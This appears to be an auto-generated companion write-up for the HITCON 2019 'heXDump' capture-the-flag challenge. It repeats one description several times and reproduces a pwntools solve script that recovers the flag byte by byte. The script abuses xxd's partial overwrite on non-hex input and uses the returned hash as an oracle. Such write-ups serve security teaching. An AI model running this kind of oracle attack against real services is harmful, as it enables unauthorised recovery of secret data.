# heXDump

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F91B6DB2410EC5E8`
> Repository: pwning/public-writeup
> Original path: hitcon2019/heXDump/solve.py
> Source: https://github.com/pwning/public-writeup/blob/f335f8e27289ab8cc74a0bb76006b4c852e37af5/hitcon2019/heXDump/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Hitcon 2019
**Difficulty:** 

## Description

The overall idea of the exploit is that if we send non-hex characters to xxd,
then xxd will not overwrite the rest of the file, so we can keep on trying
prefixes by partial overwriting the flag, and if they hash to the same thing
as the flag then that must be the prefix of the flag.  Go byte-by-byte until
we recovered the full thing.

## Concept

The overall idea of the exploit is that if we send non-hex characters to xxd,
then xxd will not overwrite the rest of the file, so we can keep on trying
prefixes by partial overwriting the flag, and if they hash to the same thing
as the flag then that must be the prefix of the flag.  Go byte-by-byte until
we recovered the full thing.

## Objective

Use the documented heXDump script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- heXDump
- miscellaneous

## Tools

pwntools, file

## Phases

### analysis: Review the documented script

The overall idea of the exploit is that if we send non-hex characters to xxd,
then xxd will not overwrite the rest of the file, so we can keep on trying
prefixes by partial overwriting the flag, and if they hash to the same thing
as the flag then that must be the prefix of the flag.  Go byte-by-byte until
we recovered the full thing.

**Expected:** The script's inputs and assumptions match the target.

### exploitation: heXDump

Run the documented heXDump script with challenge-specific values.

```python
"""
The overall idea of the exploit is that if we send non-hex characters to xxd,
then xxd will not overwrite the rest of the file, so we can keep on trying
prefixes by partial overwriting the flag, and if they hash to the same thing
as the flag then that must be the prefix of the flag.  Go byte-by-byte until
we recovered the full thing.
"""

from pwn import *

r = remote("{target_ip}", 21700)

# write the flag into our file
r.sendlineafter(b"quit\n", "1337")
# read the hash of the flag
r.sendlineafter(b"quit\n", "2")
target = r.recvuntil("\n")
print("TARGET")
print(target)

# we know the flag starts with "hitcon"
known = b"hitcon"

import binascii
import string

while True:
	pre = len(known)
	print(known)
	# check every potential next printable character in the flag for if it yields
	# the target hash (i.e. we have a correct prefix to flag)
	for potential in bytes(string.printable, "utf-8"):
		# for some reason, xxd -r partial overwrites if you throw
		# non-hex characters at the end of your input, so we partial
		# overwrite with every possible beginning byte then check
		# the hash
		trial = binascii.hexlify(known + bytes([potential])) + b"........"
		r.sendline("1")
		r.sendline(trial)
		r.sendline("2")
	for potential in bytes(string.printable, "utf-8"):
		r.recvuntil(b"quit\n")
		r.recvuntil("format)\n")
		r.recvuntil(b"quit\n")
		result = r.recvuntil("\n")
		print(result)
		if result == target:
			print("GOT ONE:")
			known += bytes([potential])
	if pre == len(known):
		# if we didn't add something to our known prefix, then we
		# have the entire flag
		break

print(known)
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `pwning/public-writeup`
- Path: `hitcon2019/heXDump/solve.py`
- Commit: `f335f8e27289ab8cc74a0bb76006b4c852e37af5`
- URL: https://github.com/pwning/public-writeup/blob/f335f8e27289ab8cc74a0bb76006b4c852e37af5/hitcon2019/heXDump/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
